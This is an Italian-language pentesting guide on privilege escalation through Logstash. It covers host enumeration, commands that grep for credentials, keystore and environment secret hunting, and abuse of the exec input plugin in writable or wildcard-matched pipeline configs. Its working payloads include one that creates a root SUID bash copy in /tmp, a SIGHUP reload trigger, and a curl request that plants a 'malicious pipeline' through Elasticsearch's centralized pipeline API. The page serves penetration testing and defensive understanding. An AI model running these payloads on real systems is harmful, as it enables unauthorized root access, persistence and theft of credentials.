# <span class="translation-source-anchor" id="logstash-privilege-escalation"></span>Escalation dei privilegi in Logstash

{{#include ../../banners/hacktricks-training.md}}

## Logstash

Logstash viene utilizzato per **raccogliere, trasformare e distribuire i log** tramite un sistema noto come **pipeline**. Queste pipeline sono composte da fasi di **input**, **filtro** e **output** .<sup>[[4]](#references)</sup> Un aspetto interessante emerge quando Logstash opera su una macchina compromessa.

### <span class="translation-source-anchor" id="pipeline-configuration"></span>Configurazione delle pipeline

Nelle installazioni dei pacchetti Debian e RPM, le pipeline si configurano tramite **/etc/logstash/pipelines.yml**, che elenca i percorsi delle configurazioni delle pipeline; nelle altre distribuzioni, `pipelines.yml` si trova nella directory `path.settings` di Logstash.<sup>[[5]](#references)[[6]](#references)</sup>

```yaml
# Define your pipelines here. Multiple pipelines can be defined.
# For details on multiple pipelines, refer to the documentation:
# https://www.elastic.co/guide/en/logstash/current/multiple-pipelines.html

- pipeline.id: main
  path.config: "/etc/logstash/conf.d/*.conf"
- pipeline.id: example
  path.config: "/usr/share/logstash/pipeline/1*.conf"
  pipeline.workers: 6
```

Questo file indica dove si trovano i file **.conf** che contengono le configurazioni delle pipeline. Quando si utilizza un **output Elasticsearch**, controlla le impostazioni `user`/`password`, `cloud_auth` o `api_key`; i privilegi effettivi dell'account dipendono da Elasticsearch. Un glob `path.config` carica tutti i file corrispondenti per quella pipeline.<sup>[[6]](#references)[[7]](#references)[[11]](#references)</sup>

Se Logstash viene avviato con `-f <directory>` anziché con `pipelines.yml`, `-f` ha la precedenza e **tutti i file presenti in quella directory vengono concatenati in ordine lessicografico e analizzati come un'unica configurazione**.<sup>[[6]](#references)[[7]](#references)</sup> Questo comporta 2 implicazioni per l'attacco:

- Un file aggiunto, come `000-input.conf` o `zzz-output.conf`, può modificare il modo in cui viene assemblata la pipeline finale
- Un file malformato può far fallire la convalida della configurazione combinata; durante il ricaricamento, Logstash mantiene la pipeline precedente, quindi convalida i payload prima di affidarti al ricaricamento automatico.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="fast-enumeration-on-a-compromised-host"></span>Ricognizione rapida su un host compromesso

Su una macchina con Logstash installato, controlla rapidamente:

```bash
ps aux | grep -i logstash
systemctl cat logstash 2>/dev/null
cat /etc/logstash/pipelines.yml 2>/dev/null
cat /etc/logstash/logstash.yml 2>/dev/null
find /etc/logstash /usr/share/logstash -maxdepth 3 -type f \( -name '*.conf' -o -name 'logstash.yml' -o -name 'pipelines.yml' \) -ls
rg -n --hidden -S 'password|passwd|api[_-]?key|cloud_auth|ssl_keystore_password|truststore_password|user\s*=>|hosts\s*=>' /etc/logstash /usr/share/logstash 2>/dev/null
```

Verifica anche se l'API di monitoraggio locale è raggiungibile. Per impostazione predefinita, è in ascolto su **127.0.0.1:9600**, in genere sufficiente dopo aver ottenuto accesso all'host.<sup>[[8]](#references)</sup>

```bash
curl -s http://127.0.0.1:9600/?pretty
curl -s http://127.0.0.1:9600/_node/pipelines?pretty
curl -s http://127.0.0.1:9600/_node/stats/pipelines?pretty
```

Questi endpoint espongono gli ID e le impostazioni delle pipeline, le metriche di runtime e i contatori di successi o errori del ricaricamento della configurazione, aiutando a verificare se una modifica è stata accettata.<sup>[[8]](#references)[[17]](#references)[[18]](#references)</sup>

Se una credenziale recuperata è destinata a **Elasticsearch**, consulta [quest'altra pagina su Elasticsearch](../../network-services-pentesting/9200-pentesting-elasticsearch.md).

### <span class="translation-source-anchor" id="file-input-feeding-a-dynamic-command-output"></span>Input da file che alimenta un output di comando dinamico

Una configurazione della pipeline può essere di sola lettura per l'utente corrente, mentre il relativo [input da file](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-file) monitora un percorso su cui l'utente può scrivere. Segui la pipeline caricata da quell'input, attraverso eventuali [estrazioni di campi Grok](https://www.elastic.co/docs/reference/logstash/plugins/plugins-filters-grok), fino a un [output exec](https://www.elastic.co/docs/reference/logstash/plugins/plugins-outputs-exec). L'output exec passa il valore di `command` tramite una shell e sostituisce i valori `%{field}` senza sanificare i metacaratteri della shell. Un percorso di input scrivibile è un possibile indizio di escalation dei privilegi solo se il servizio in esecuzione ha un'identità con privilegi più elevati, il file dell'utente può effettivamente essere acquisito dall'input monitorato, i filtri e le condizioni dell'output indirizzano il suo contenuto nel campo del comando e il plugin di output è installato e attivo. Controlla separatamente i permessi di ricerca e scrittura della directory, lo stato di tracciamento dell'input da file e l'account di servizio effettivo; durante la ricognizione passiva, non scrivere un evento di test né invocare l'output.

### <span class="translation-source-anchor" id="privilege-escalation-via-writable-pipelines"></span>Escalation dei privilegi tramite pipeline scrivibili

Per tentare l’escalation dei privilegi, individua innanzitutto l’utente con cui è effettivamente in esecuzione il servizio Logstash; non dare per scontato che sia root o l’utente **logstash** . Assicurati di soddisfare **uno** di questi criteri:

- Avere **accesso in scrittura** a un file **.conf** di una pipeline **oppure**
- Il file **/etc/logstash/pipelines.yml** usa un carattere jolly e puoi scrivere nella cartella di destinazione.<sup>[[6]](#references)[[7]](#references)</sup>

Inoltre, deve essere soddisfatta **una** delle seguenti condizioni:

- Possibilità di riavviare il servizio Logstash **oppure**
- Nel file **/etc/logstash/logstash.yml** è impostato **config.reload.automatic: true** .<sup>[[1]](#references)[[15]](#references)</sup>

Se nella configurazione è presente un carattere jolly, creando un file che corrisponde a questo carattere jolly è possibile eseguire comandi.<sup>[[7]](#references)[[9]](#references)</sup> Per esempio:

```bash
input {
  exec {
    command => "whoami"
    interval => 120
  }
}

output {
  file {
    path => "/tmp/output.log"
    codec => rubydebug
  }
}
```

Qui, **interval** determina la frequenza di esecuzione in secondi. Nell’esempio, il comando **whoami** viene eseguito ogni 120 secondi e il suo output viene inviato a **/tmp/output.log**.<sup>[[9]](#references)</sup>

Con **config.reload.automatic: true** in **/etc/logstash/logstash.yml**, Logstash rileva e applica automaticamente le configurazioni delle pipeline nuove o modificate senza bisogno di riavviare il servizio.<sup>[[1]](#references)[[15]](#references)</sup> Se non c’è un carattere jolly, è comunque possibile modificare le configurazioni esistenti, ma è consigliabile procedere con cautela per evitare interruzioni.

### <span class="translation-source-anchor" id="more-reliable-pipeline-payloads"></span>Payload per pipeline più affidabili

Il plugin di input `exec` funziona ancora nelle versioni attuali e richiede `interval` o `schedule`. Viene eseguito tramite **fork** della JVM di Logstash, quindi, se la memoria scarseggia, il payload potrebbe non riuscire con `ENOMEM`, anziché essere eseguito senza segnalazioni.<sup>[[9]](#references)</sup>

Se il servizio dispone di privilegi sufficienti per creare un file SUID di proprietà di root, un payload pratico per l’escalation dei privilegi è quello che lascia un artefatto persistente:

```bash
input {
  exec {
    command => "cp /bin/bash /tmp/logroot && chown root:root /tmp/logroot && chmod 4755 /tmp/logroot"
    interval => 300
  }
}
output {
  null {}
}
```

Se non hai i permessi per riavviare il servizio ma puoi inviare segnali al processo, Logstash supporta anche il ricaricamento attivato da **SIGHUP** sui sistemi Unix-like:<sup>[[1]](#references)</sup>

```bash
kill -SIGHUP $(pgrep -f logstash)
```

Tieni presente che non tutti i plugin supportano correttamente il ricaricamento. Per esempio, l’input **stdin** impedisce il ricaricamento automatico, quindi non dare per scontato che `config.reload.automatic` rilevi sempre le modifiche.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="stealing-secrets-from-logstash"></span>Sottrarre segreti da Logstash

Prima di concentrarti solo sull’esecuzione di codice, raccogli i dati a cui Logstash ha già accesso:

- Le credenziali possono comparire negli output `elasticsearch {}`, negli URL o nelle impostazioni di `http_poller`, negli input JDBC o nelle impostazioni relative al cloud; questi plugin espongono campi relativi alle credenziali che vale la pena cercare.<sup>[[11]](#references)[[12]](#references)[[13]](#references)</sup>
- Le impostazioni protette possono trovarsi in **`/etc/logstash/logstash.keystore`** o in un’altra directory `path.settings`.<sup>[[5]](#references)[[10]](#references)</sup>
- La password del keystore può essere fornita tramite **`LOGSTASH_KEYSTORE_PASS`** e le installazioni RPM/DEB caricano le variabili d’ambiente del servizio da **`/etc/sysconfig/logstash`**.<sup>[[10]](#references)</sup>
- L’espansione delle variabili d’ambiente con `${VAR}` viene risolta all’avvio di Logstash, quindi vale la pena esaminare l’ambiente del servizio.<sup>[[14]](#references)</sup>

Verifiche utili:

```bash
ls -l /etc/logstash /etc/logstash/logstash.keystore 2>/dev/null
strings /etc/logstash/conf.d/*.conf 2>/dev/null | head
tr '\0' '\n' < /proc/$(pgrep -o -f logstash)/environ 2>/dev/null | sort
cat /etc/sysconfig/logstash 2>/dev/null
journalctl -u logstash --no-pager 2>/dev/null | tail -n 200
ls -lah /var/log/logstash 2>/dev/null
```

Vale la pena verificare anche questo aspetto perché **CVE-2023-46672** ha dimostrato che, in determinate circostanze, Logstash registrava nei log informazioni sensibili, inclusi segreti conservati nel keystore e richiamati dalla configurazione; esamina i vecchi log di Logstash e le voci di `journald` se tali circostanze potrebbero essere applicabili.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="centralized-pipeline-management-abuse"></span>Abuso della gestione centralizzata delle pipeline

In alcuni ambienti, l'host **non** si affida affatto ai file `.conf` locali. Se è configurato **`xpack.management.enabled: true`** , Logstash può recuperare pipeline gestite centralmente da Elasticsearch/Kibana e, dopo aver abilitato questa modalità, le configurazioni locali delle pipeline non sono più la fonte autorevole.<sup>[[2]](#references)</sup>

Questo significa che esiste un percorso di attacco diverso:

1. Recupera le credenziali Elastic dalle impostazioni locali di Logstash, dal keystore o dai log.<sup>[[3]](#references)[[10]](#references)</sup>
2. Verifica se l'account dispone del privilegio cluster **`manage_logstash_pipelines`** .<sup>[[16]](#references)</sup>
3. Crea o sostituisci una pipeline gestita centralmente, in modo che l'host Logstash esegua il tuo payload al successivo intervallo di polling.<sup>[[2]](#references)[[16]](#references)</sup>

L'API Elasticsearch usata per questa funzionalità è:<sup>[[16]](#references)</sup>

```bash
curl -X PUT http://ELASTIC:9200/_logstash/pipeline/pwned \
  -H 'Content-Type: application/json' \
  -u user:password \
  -d '{
    "description": "malicious pipeline",
    "last_modified": "2026-01-02T02:50:51.250Z",
    "username": "user",
    "pipeline": "input { exec { command => \"id > /tmp/.ls-rce\" interval => 120 } } output { null {} }",
    "pipeline_metadata": {"type": "logstash_pipeline", "version": "1"},
    "pipeline_settings": {
      "pipeline.workers": 1,
      "pipeline.batch.size": 1,
      "pipeline.batch.delay": 50,
      "queue.type": "memory",
      "queue.max_bytes": "1gb",
      "queue.checkpoint.writes": 1024
    }
  }'
```

È particolarmente utile quando i file locali sono di sola lettura, ma Logstash è già registrato per recuperare le pipeline da remoto.<sup>[[2]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Documentazione Elastic: ricaricare il file di configurazione](https://www.elastic.co/guide/en/logstash/8.19/reloading-config.html)
- [2] [Documentazione Elastic: configurare la gestione centralizzata delle pipeline](https://www.elastic.co/guide/en/logstash/8.19/configuring-centralized-pipelines.html)
- [3] [Aggiornamento di sicurezza di Logstash 8.11.1 (ESA-2023-26) - CVE-2023-46672](https://discuss.elastic.co/t/logstash-8-11-1-security-update-esa-2023-26/347191)
- [4] [Documentazione Elastic: creare una pipeline Logstash](https://www.elastic.co/docs/reference/logstash/creating-logstash-pipeline)
- [5] [Documentazione Elastic: struttura delle directory di Logstash](https://www.elastic.co/docs/reference/logstash/dir-layout)
- [6] [Documentazione Elastic: pipeline multiple](https://www.elastic.co/docs/reference/logstash/multiple-pipelines)
- [7] [Documentazione Elastic: eseguire Logstash dalla riga di comando](https://www.elastic.co/docs/reference/logstash/running-logstash-command-line)
- [8] [Documentazione Elastic: monitorare Logstash con le API](https://www.elastic.co/docs/reference/logstash/monitoring-logstash)
- [9] [Documentazione Elastic: plugin di input Exec](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-exec)
- [10] [Documentazione Elastic: keystore dei segreti per le impostazioni sicure](https://www.elastic.co/docs/reference/logstash/keystore)
- [11] [Documentazione Elastic: plugin di output Elasticsearch](https://www.elastic.co/docs/reference/logstash/plugins/plugins-outputs-elasticsearch)
- [12] [Documentazione Elastic: plugin di input Http_poller](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-http_poller)
- [13] [Documentazione Elastic: plugin di input Jdbc](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-jdbc)
- [14] [Documentazione Elastic: usare le variabili d'ambiente](https://www.elastic.co/docs/reference/logstash/environment-variables)
- [15] [Documentazione Elastic: logstash.yml](https://www.elastic.co/docs/reference/logstash/logstash-settings-file)
- [16] [API Elasticsearch: crea o aggiorna una pipeline Logstash](https://www.elastic.co/docs/api/doc/elasticsearch/operation/operation-logstash-put-pipeline)
- [17] [API Logstash: ottieni le impostazioni delle pipeline](https://www.elastic.co/docs/api/doc/logstash/operation/operation-nodeinfopipelines)
- [18] [API Logstash: ottieni le statistiche delle pipeline](https://www.elastic.co/docs/api/doc/logstash/operation/operation-nodestatspipelines)

{{#include ../../banners/hacktricks-training.md}}
